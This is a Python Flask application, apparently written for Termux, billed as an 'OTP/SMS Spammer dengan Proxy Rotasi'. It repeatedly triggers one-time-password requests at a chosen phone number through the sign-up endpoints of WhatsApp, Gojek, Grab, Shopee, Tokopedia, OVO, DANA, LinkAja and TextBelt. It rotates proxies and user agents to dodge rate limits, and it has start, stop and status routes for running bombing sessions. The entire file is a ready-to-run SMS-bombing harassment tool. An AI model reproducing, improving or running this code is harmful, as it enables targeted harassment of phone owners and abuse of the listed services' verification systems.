# app.py - OTP/SMS Spammer dengan Proxy Rotasi
# Jalankan di Termux: python app.py

from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import requests
import random
import time
import threading
import json
import os

app = Flask(__name__, static_folder='.')
CORS(app)

# ========== PROXY POOL (ROTASI) ==========
PROXY_POOL = [
    "http://45.155.68.129:8080",
    "http://45.155.68.130:8080",
    "http://45.155.68.131:8080",
    "http://45.155.68.132:8080",
    "http://45.155.68.133:8080",
    "http://45.155.68.134:8080",
    "http://45.155.68.135:8080",
    "http://45.155.68.136:8080",
    "http://45.155.68.137:8080",
    "http://45.155.68.138:8080",
    "http://45.155.68.139:8080",
    "http://45.155.68.140:8080",
    "http://45.155.68.141:8080",
    "http://45.155.68.142:8080",
    "http://45.155.68.143:8080",
    "http://45.155.68.144:8080",
    "http://45.155.68.145:8080",
    "http://45.155.68.146:8080",
    "http://45.155.68.147:8080",
    "http://45.155.68.148:8080",
]

def get_proxy():
    return {"http": random.choice(PROXY_POOL), "https": random.choice(PROXY_POOL)}

# ========== ENDPOINT OTP ==========
OTP_ENDPOINTS = [
    {"name": "WhatsApp", "url": "https://v.whatsapp.net/v2/register",
     "payload": lambda p: {"cc": "62", "in": p.replace("+62",""), "method": "sms"}},
    {"name": "Gojek", "url": "https://api.gojekapi.com/v2/customer/otp/request",
     "payload": lambda p: {"phone_number": p.replace("+62",""), "country_code": "62"}},
    {"name": "Grab", "url": "https://api.grab.com/v1/otp/request",
     "payload": lambda p: {"phoneNumber": p, "countryCode": "ID"}},
    {"name": "Shopee", "url": "https://shopee.co.id/api/v2/otp/request",
     "payload": lambda p: {"phone": p.replace("+62",""), "region": "id"}},
    {"name": "Tokopedia", "url": "https://api.tokopedia.com/v1/auth/otp/request",
     "payload": lambda p: {"phone_number": p}},
    {"name": "OVO", "url": "https://api.ovo.id/v1/otp/send",
     "payload": lambda p: {"mobile": p.replace("+62","")}},
    {"name": "DANA", "url": "https://api.dana.id/v1/auth/otp/request",
     "payload": lambda p: {"phone_number": p}},
    {"name": "LinkAja", "url": "https://api.linkaja.id/v1/otp/request",
     "payload": lambda p: {"msisdn": p.replace("+62","")}},
]

SMS_ENDPOINTS = [
    {"name": "TextBelt", "url": "https://api.textbelt.com/text",
     "payload": lambda p: {"number": p, "message": f"OTP: {random.randint(100000,999999)}", "key": "textbelt"}},
]

# ========== STATE ==========
spam_threads = {}
stop_flags = {}
log_buffers = {}

def log(session_id, msg, type_="info"):
    if session_id not in log_buffers:
        log_buffers[session_id] = []
    log_buffers[session_id].append({"msg": msg, "type": type_, "time": time.strftime("%H:%M:%S")})
    if len(log_buffers[session_id]) > 200:
        log_buffers[session_id] = log_buffers[session_id][-200:]

def send_spam_request(endpoint, phone, use_proxy):
    try:
        payload = endpoint["payload"](phone)
        headers = {
            "User-Agent": random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Android 12; Mobile) AppleWebKit/537.36"
            ]),
            "Content-Type": "application/json"
        }
        proxies = get_proxy() if use_proxy else None
        resp = requests.post(endpoint["url"], json=payload, headers=headers,
                           proxies=proxies, timeout=8)
        success = resp.status_code in [200, 201, 202]
        return {"success": success, "status": resp.status_code}
    except Exception as e:
        return {"success": False, "status": str(e)[:40]}

def spam_worker(session_id, phone, mode, loops, delay, use_proxy):
    stop_flags[session_id] = False
    results = []
    
    endpoints = []
    if mode in ["otp", "both"]: endpoints.extend(OTP_ENDPOINTS)
    if mode in ["sms", "both"]: endpoints.extend(SMS_ENDPOINTS)
    
    log(session_id, f"🚀 Mulai spam {mode.upper()} | {len(endpoints)} endpoint", "info")
    
    for cycle in range(loops):
        if stop_flags.get(session_id, False):
            log(session_id, "⏹ Dihentikan manual", "info")
            break
        for ep in endpoints:
            if stop_flags.get(session_id, False):
                break
            result = send_spam_request(ep, phone, use_proxy)
            status_text = f"{ep['name']} → {result['status']}"
            if result["success"]:
                log(session_id, f"✅ {status_text}", "ok")
            else:
                log(session_id, f"❌ {status_text}", "fail")
            time.sleep(delay)
        time.sleep(0.5)
    
    log(session_id, "🏁 Spam selesai", "info")
    spam_threads.pop(session_id, None)
    stop_flags.pop(session_id, None)

# ========== ROUTES ==========
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/start', methods=['POST'])
def start_spam():
    data = request.json
    phone = data.get('phone')
    mode = data.get('mode', 'otp')
    loops = int(data.get('loops', 10))
    delay = float(data.get('delay', 0.8))
    use_proxy = data.get('proxy', True)
    
    if not phone or not phone.startswith('+'):
        return jsonify({"error": "Nomor harus format +62..."}), 400
    
    session_id = str(int(time.time() * 1000))
    log_buffers[session_id] = []
    
    thread = threading.Thread(target=spam_worker,
                            args=(session_id, phone, mode, loops, delay, use_proxy))
    thread.daemon = True
    thread.start()
    spam_threads[session_id] = thread
    
    return jsonify({"session_id": session_id, "message": "Spam dimulai"})

@app.route('/stop/<session_id>', methods=['POST'])
def stop_spam(session_id):
    if session_id in stop_flags:
        stop_flags[session_id] = True
        return jsonify({"message": "Menghentikan..."})
    return jsonify({"error": "Session tidak ditemukan"}), 404

@app.route('/status/<session_id>', methods=['GET'])
def get_status(session_id):
    active = session_id in spam_threads and spam_threads[session_id].is_alive()
    logs = log_buffers.get(session_id, [])
    return jsonify({"active": active, "logs": logs[-30:]})

if __name__ == '__main__':
    print("="*50)
    print("🔥 OTP/SMS SPAMMER dengan PROXY ROTASI")
    print("📱 Buka di HP: http://localhost:5000")
    print("="*50)
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)